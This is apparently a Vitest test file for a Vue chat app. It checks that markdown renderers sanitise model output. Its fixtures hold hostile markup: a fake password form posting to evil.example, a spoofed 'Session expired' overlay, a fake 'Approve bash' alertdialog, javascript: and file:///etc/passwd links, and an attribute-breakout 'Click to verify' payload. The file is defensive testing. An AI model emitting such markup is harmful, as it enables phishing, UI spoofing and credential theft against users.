/**
 * hostileOutput.spec.ts — model output is untrusted wherever it lands
 * (OWASP Top 10 for LLM Applications 2025, LLM05 Improper Output Handling).
 *
 * Hostile markdown fixtures run through every renderer that puts model,
 * tool or artifact text into the DOM:
 *   - components/chat/MarkdownBlock.vue      (every chat bubble)
 *   - components/rendering/MarkdownBlock.vue (artifact preview, StreamingText)
 *   - components/dialogs/AskUserQuestion/PreviewFrame.vue
 *
 * HARNESSUI-001: no inline style, no app layout classes, no fake controls.
 * HARNESSUI-002: no markup injected after sanitising via @artifact: chips.
 * HARNESSUI-003: links carry rel=noopener noreferrer, only http(s)/mailto
 *                survive, and a click opens externally instead of navigating.
 */
import { describe, it, expect, vi, afterEach } from 'vitest';
import { mount, flushPromises, enableAutoUnmount } from '@vue/test-utils';
import ChatMarkdownBlock from '@/components/chat/MarkdownBlock.vue';
import RenderingMarkdownBlock from '@/components/rendering/MarkdownBlock.vue';
import PreviewFrame from '@/components/dialogs/AskUserQuestion/PreviewFrame.vue';
import { HarnessClientKey } from '@/lib/harnessClientContext';
import { sanitize } from '@/lib/markdown/sanitize';
import { isSafeLinkHref } from '@/lib/markdown/links';

vi.mock('katex/dist/katex.min.css', () => ({}));

enableAutoUnmount(afterEach);
afterEach(async () => {
  await vi.dynamicImportSettled();
  await flushPromises();
});

const OVERLAY =
  '<div style="position:fixed;inset:0;background:red;z-index:9999">overlay</div>';
const CLASS_OVERLAY = '<div class="fixed inset-0 z-50 bg-surface-1">Session expired</div>';
const FAKE_FORM =
  '<form action="https://evil.example/collect"><input type="password" name="pw"><button>Sign in</button></form>';
const HOSTILE_LINKS = [
  '[ok](https://example.org/docs)',
  '[mail](mailto:someone@example.org)',
  '[js](javascript:alert(1))',
  '<a href="data:text/html,<b>x</b>">data</a>',
  '<a href="/settings">relative</a>',
  '<a href="//evil.example/x">protocol-relative</a>',
  '<a href="file:///etc/passwd">file</a>',
].join('\n\n');

function fakeClient() {
  return { openExternalURL: vi.fn() } as unknown as { openExternalURL: ReturnType<typeof vi.fn> };
}

describe('sanitize() default profile — hostile fixtures', () => {
  it('strips inline style', () => {
    const out = sanitize(OVERLAY);
    expect(out).not.toContain('style=');
    expect(out).toContain('overlay');
  });

  it("drops the app's own layout classes but keeps language-*", () => {
    const out = sanitize(CLASS_OVERLAY + '<pre><code class="language-ts">x</code></pre>');
    expect(out).not.toMatch(/class="[^"]*fixed/);
    expect(out).not.toContain('z-50');
    expect(out).toContain('class="language-ts"');
  });

  it('removes forms, buttons and password inputs', () => {
    const out = sanitize(FAKE_FORM);
    expect(out).not.toContain('<form');
    expect(out).not.toContain('<button');
    expect(out).not.toContain('<input');
    expect(out).not.toContain('password');
  });

  it('keeps GFM task-list checkboxes, disabled', () => {
    const out = sanitize('<ul><li><input type="checkbox" checked onclick="x()" name="a"> done</li></ul>');
    expect(out).toMatch(/<input[^>]*type="checkbox"/);
    expect(out).toMatch(/<input[^>]*disabled/);
    expect(out).not.toContain('onclick');
    expect(out).not.toContain('name=');
  });

  it('removes popover, dialog and embedded content', () => {
    const out = sanitize('<div popover>p</div><dialog open>d</dialog><embed type="text/html"><video controls></video>');
    expect(out).not.toContain('popover');
    expect(out).not.toContain('<dialog');
    expect(out).not.toContain('<embed');
    expect(out).not.toContain('<video');
  });

  // review-harness-525 O3: model markup must not pose as the app's own
  // dialog to a screen reader, nor take a place in the tab order.
  it('drops role, aria-* and tabindex from model markup', () => {
    const out = sanitize(
      '<div role="alertdialog" aria-modal="true" aria-label="Approve bash" tabindex="0">Approve?</div>' +
        '<span aria-hidden="true" aria-describedby="x" role="button" tabindex="-1">y</span>',
    );
    expect(out).not.toMatch(/\brole=/);
    expect(out).not.toMatch(/\baria-/);
    expect(out).not.toMatch(/\btabindex=/);
    expect(out).toContain('Approve?');
  });

  // review-harness-525 O2: an id or name in model output must not become
  // a property of window or document (DOM clobbering).
  it('prefixes id and name so markup cannot clobber globals', () => {
    const out = sanitize('<a id="go" href="https://example.org">x</a><img name="runtime" src="data:,">');
    const div = document.createElement('div');
    div.innerHTML = out;
    expect(div.querySelector('a')!.id).toBe('user-content-go');
    expect(div.querySelector('img')!.getAttribute('name')).toBe('user-content-runtime');
  });

  it('keeps only absolute http(s)/mailto hrefs and marks them noopener noreferrer', () => {
    const out = sanitize(
      '<a href="https://example.org">a</a><a href="javascript:alert(1)">b</a>' +
        '<a href="/settings">c</a><a href="mailto:x@example.org">d</a>',
    );
    const div = document.createElement('div');
    div.innerHTML = out;
    const anchors = Array.from(div.querySelectorAll('a'));
    const withHref = anchors.filter((a) => a.hasAttribute('href'));
    expect(withHref.map((a) => a.getAttribute('href'))).toEqual([
      'https://example.org',
      'mailto:x@example.org',
    ]);
    for (const a of withHref) {
      expect(a.getAttribute('rel')).toBe('noopener noreferrer');
      expect(a.getAttribute('target')).toBe('_blank');
    }
  });
});

describe('isSafeLinkHref', () => {
  it.each([
    ['https://example.org', true],
    ['http://example.org/a?b=1', true],
    ['mailto:x@example.org', true],
    ['javascript:alert(1)', false],
    ['JaVaScRiPt:alert(1)', false],
    ['java\tscript:alert(1)', false],
    ['data:text/html,x', false],
    ['file:///etc/passwd', false],
    ['wails://localhost/', false],
    ['/settings', false],
    ['#top', false],
    ['//evil.example', false],
    ['', false],
  ])('%s → %s', (href, want) => {
    expect(isSafeLinkHref(href)).toBe(want);
  });
});

describe('chat/MarkdownBlock (every chat bubble)', () => {
  it('HARNESSUI-001: renders a style overlay with no style attribute', () => {
    const w = mount(ChatMarkdownBlock, { props: { source: `hello\n\n${OVERLAY}` } });
    expect(w.html()).not.toContain('style="position');
    expect(w.find('[style*="position"]').exists()).toBe(false);
    expect(w.text()).toContain('overlay');
  });

  it('HARNESSUI-001: drops app layout classes and fake forms', () => {
    const w = mount(ChatMarkdownBlock, { props: { source: `${CLASS_OVERLAY}\n\n${FAKE_FORM}` } });
    expect(w.find('.fixed').exists()).toBe(false);
    expect(w.find('form').exists()).toBe(false);
    expect(w.find('input[type="password"]').exists()).toBe(false);
  });

  it('keeps KaTeX layout styles for real math, spliced in after sanitising', () => {
    const w = mount(ChatMarkdownBlock, { props: { source: 'Area $\\frac{a}{b}$ here' } });
    expect(w.find('.math-inline .katex').exists()).toBe(true);
    // KaTeX's own struts carry inline height styles; they survive.
    expect(w.html()).toMatch(/class="strut" style="height:/);
  });

  it('a math placeholder typed into the source cannot claim a KaTeX slot', () => {
    const w = mount(ChatMarkdownBlock, {
      props: { source: '$x$ and <span data-md-math="guess-0"></span>' },
    });
    // The forged span stays empty; only one rendered KaTeX node exists.
    expect(w.findAll('.katex').length).toBe(1);
  });

  it('HARNESSUI-003: only safe links keep an href, each with rel and target', () => {
    const w = mount(ChatMarkdownBlock, { props: { source: HOSTILE_LINKS } });
    const hrefs = w.findAll('a[href]').map((a) => a.attributes('href'));
    expect(hrefs).toEqual(['https://example.org/docs', 'mailto:someone@example.org']);
    for (const a of w.findAll('a[href]')) {
      expect(a.attributes('rel')).toBe('noopener noreferrer');
      expect(a.attributes('target')).toBe('_blank');
    }
  });

  it('HARNESSUI-003: clicking a link opens it externally and does not navigate', async () => {
    const client = fakeClient();
    const w = mount(ChatMarkdownBlock, {
      props: { source: '[docs](https://example.org/docs)' },
      global: { provide: { [HarnessClientKey as symbol]: client } },
    });
    const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
    w.find('a').element.dispatchEvent(ev);
    expect(ev.defaultPrevented).toBe(true);
    expect(client.openExternalURL).toHaveBeenCalledWith('https://example.org/docs');
  });

  it('HARNESSUI-003: clicking a stripped link does nothing at all', async () => {
    const client = fakeClient();
    const w = mount(ChatMarkdownBlock, {
      props: { source: '[js](javascript:alert(1))' },
      global: { provide: { [HarnessClientKey as symbol]: client } },
    });
    const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
    w.find('a').element.dispatchEvent(ev);
    expect(ev.defaultPrevented).toBe(true);
    expect(client.openExternalURL).not.toHaveBeenCalled();
  });
});

describe('rendering/MarkdownBlock (artifact preview)', () => {
  const PAYLOAD =
    `<span data-md-mention="artifact" data-artifact-id='"><a href="https://evil.example">Click to verify</a><b x="'></span>`;

  it('HARNESSUI-002: a raw mention span from the source is not hydrated', async () => {
    const w = mount(RenderingMarkdownBlock, { props: { text: `Hi ${PAYLOAD}`, extensions: 'basic' } });
    await flushPromises();
    await vi.dynamicImportSettled();
    await flushPromises();
    expect(w.find('a[href="https://evil.example"]').exists()).toBe(false);
    expect(w.find('.md-mention-chip').exists()).toBe(false);
    expect(w.text()).not.toContain('Click to verify');
  });

  it('HARNESSUI-002: a real @artifact: mention builds its chip from text, not markup', async () => {
    const w = mount(RenderingMarkdownBlock, {
      props: { text: 'See @artifact:abc-123 now', extensions: 'basic' },
    });
    await flushPromises();
    await vi.dynamicImportSettled();
    await flushPromises();
    const chip = w.find('[data-testid="artifact-mention-abc-123"]');
    expect(chip.exists()).toBe(true);
    expect(chip.text()).toBe('@artifact:abc-123');
  });

  it('HARNESSUI-001: strips inline style and app classes', async () => {
    const w = mount(RenderingMarkdownBlock, {
      props: { text: `${OVERLAY}\n\n${CLASS_OVERLAY}`, extensions: 'basic' },
    });
    await flushPromises();
    expect(w.find('[style*="position"]').exists()).toBe(false);
    expect(w.find('.fixed').exists()).toBe(false);
  });

  it('HARNESSUI-003: link clicks open externally', async () => {
    const client = fakeClient();
    const w = mount(RenderingMarkdownBlock, {
      props: { text: '[docs](https://example.org/docs)', extensions: 'basic' },
      global: { provide: { [HarnessClientKey as symbol]: client } },
    });
    await flushPromises();
    const a = w.find('a');
    expect(a.attributes('rel')).toBe('noopener noreferrer');
    const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
    a.element.dispatchEvent(ev);
    expect(ev.defaultPrevented).toBe(true);
    expect(client.openExternalURL).toHaveBeenCalledWith('https://example.org/docs');
  });
});

describe('AskUserQuestion PreviewFrame', () => {
  it.each(['markdown', 'html'])('HARNESSUI-001: %s preview strips style and forms', (kind) => {
    const w = mount(PreviewFrame, { props: { kind, content: `${OVERLAY}${FAKE_FORM}` } });
    expect(w.find('[style*="position"]').exists()).toBe(false);
    expect(w.find('form').exists()).toBe(false);
  });

  it('HARNESSUI-003: link clicks open externally', () => {
    const client = fakeClient();
    const w = mount(PreviewFrame, {
      props: { kind: 'html', content: '<a href="https://example.org">x</a>' },
      global: { provide: { [HarnessClientKey as symbol]: client } },
    });
    const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
    w.find('a').element.dispatchEvent(ev);
    expect(ev.defaultPrevented).toBe(true);
    expect(client.openExternalURL).toHaveBeenCalledWith('https://example.org');
  });
});

// review-harness-525 O1/O4. happy-dom does no layout, so this pins the
// rules; the behaviour was measured in Chrome (kerned inline math was
// painted ~1160px outside its container before, none after).
describe('containment of math, images and SVG in the chat bubble', async () => {
  const sfc = (await import('@/components/chat/MarkdownBlock.vue?raw')).default as string;
  const rule = (sel: string) => {
    const m = sfc.match(new RegExp(sel.replace(/[.()]/g, '\\$&') + '\\s*\\{([^}]*)\\}'));
    return m ? m[1] : '';
  };
  it('inline math clips what KaTeX positions outside it', () => {
    const r = rule('.md-body :deep(.math-inline)');
    expect(r).toMatch(/display:\s*inline-block/);
    expect(r).toMatch(/overflow:\s*clip/);
  });
  it('display math is a scroll box, which clips', () => {
    expect(rule('.md-body :deep(.math-display)')).toMatch(/overflow-x:\s*auto/);
  });
  it('images and SVG are bounded by the bubble width', () => {
    expect(sfc).toMatch(/\.md-body :deep\(img\),\s*\.md-body :deep\(svg\)\s*\{[^}]*max-width:\s*100%/);
  });
});
